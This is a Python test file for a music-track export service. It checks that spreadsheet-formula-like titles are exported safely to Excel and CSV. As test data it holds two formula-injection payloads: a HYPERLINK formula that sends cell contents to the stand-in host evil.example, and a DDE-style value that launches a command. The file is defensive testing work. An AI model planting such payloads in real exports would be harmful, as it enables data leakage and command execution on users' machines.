"""Titles that look like spreadsheet formulas are exported as text (K2)."""

import csv

import pytest

from cuepoint.services.export_service import ExportService
from cuepoint.utils.spreadsheet_text import csv_safe

EVIL = '=HYPERLINK("https://evil.example/?d="&B2,"Click")'
COLUMNS = ("track_id", "title", "artist", "score")


def _rows():
    return [
        {"track_id": 1, "title": EVIL, "artist": "+cmd|' /C calc'!A0", "score": -5.5},
        {"track_id": 2, "title": "Plain", "artist": "@x", "score": 3},
    ]


def test_excel_export_stores_formula_text_as_text(tmp_path):
    openpyxl = pytest.importorskip("openpyxl")
    out = tmp_path / "review.xlsx"
    ExportService().export_table(
        COLUMNS, _rows(), str(out), "excel", sheet_title="Review"
    )
    sheet = openpyxl.load_workbook(out).active
    assert sheet["B2"].data_type == "s" and sheet["B2"].value == EVIL
    assert sheet["C2"].data_type == "s"
    assert sheet["D2"].value == -5.5  # a number stays a number
    assert sheet["B3"].value == "Plain"


def test_csv_export_neutralises_formula_starts_but_keeps_numbers(tmp_path):
    out = tmp_path / "review.csv"
    ExportService().export_table(COLUMNS, _rows(), str(out), "csv")
    with open(out, encoding="utf-8-sig", newline="") as handle:
        rows = list(csv.reader(handle))
    assert rows[1][1] == "'" + EVIL
    assert rows[1][2].startswith("'+")
    assert rows[1][3] == "-5.5"
    assert rows[2][1] == "Plain"


def test_csv_safe_leaves_ordinary_values_alone():
    assert csv_safe("Strobe") == "Strobe"
    assert csv_safe(7) == 7
    assert csv_safe("") == ""
